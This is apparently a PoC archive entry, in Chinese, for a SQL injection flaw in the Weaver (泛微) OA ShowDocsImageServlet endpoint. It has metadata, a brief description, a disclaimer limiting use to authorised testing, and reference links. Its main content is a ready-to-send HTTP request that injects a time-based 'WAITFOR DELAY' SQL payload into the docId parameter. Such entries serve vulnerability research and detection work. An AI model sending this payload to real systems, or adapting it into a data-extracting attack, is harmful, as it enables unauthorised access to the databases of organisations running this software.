---
title: 泛微OA ShowDocsImage SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 泛微
product: 泛微OA
published: '2025-09-09'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10185.html
biupoc_url: https://poc.biu.life/ti/q-vPwb9gZXj4etfK2FVxxmWmZgLw6MsEsfwanHsFXhxLRP8MdjfQudu81kUVd5UmuolacvUM9B1_aujyjtIrkCU
references:
- https://security.zone.ci/aliyun/ali_nonvd/243599.html
- https://cn-sec.com/archives/2024600.html
- https://zhuanlan.zhihu.com/p/669821697
- https://bbs.decoyit.com/thread-592-1-1.html
- https://stack.chaitin.com/techblog/detail/180
- https://cn-sec.com/archives/2604438.html
- https://download.xray.cool/vul/453vul.pdf
---

# 泛微OA ShowDocsImage SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/q-vPwb9gZXj4etfK2FVxxmWmZgLw6MsEsfwanHsFXhxLRP8MdjfQudu81kUVd5UmuolacvUM9B1_aujyjtIrkCU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：泛微OA
- **收录日期**：2025-09-09
- **PoC 状态**：Public

## 描述

泛微OA ShowDocsImage 存在SQL注入漏洞，攻击者可以利用该漏洞获取数据库敏感信息，进而控制整个系统。

## PoC

```http
GET /weaver/weaver.docs.docs.ShowDocsImageServlet?docId=1%20WAITFOR%20DELAY%20'0%3a0%3a0' HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Cookie: JSESSIONID=aaaXESw-8zhzlc-6bfm9y; ecology_JSessionid=aaaXESw-8zhzlc-6bfm9y
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2025/2025_泛微oa-showdocsimage-sql注入漏洞.http`](../../pocs/2025/2025_泛微oa-showdocsimage-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10185.html
- https://security.zone.ci/aliyun/ali_nonvd/243599.html
- https://cn-sec.com/archives/2024600.html
- https://zhuanlan.zhihu.com/p/669821697
- https://bbs.decoyit.com/thread-592-1-1.html
- https://stack.chaitin.com/techblog/detail/180
- https://cn-sec.com/archives/2604438.html
- https://download.xray.cool/vul/453vul.pdf
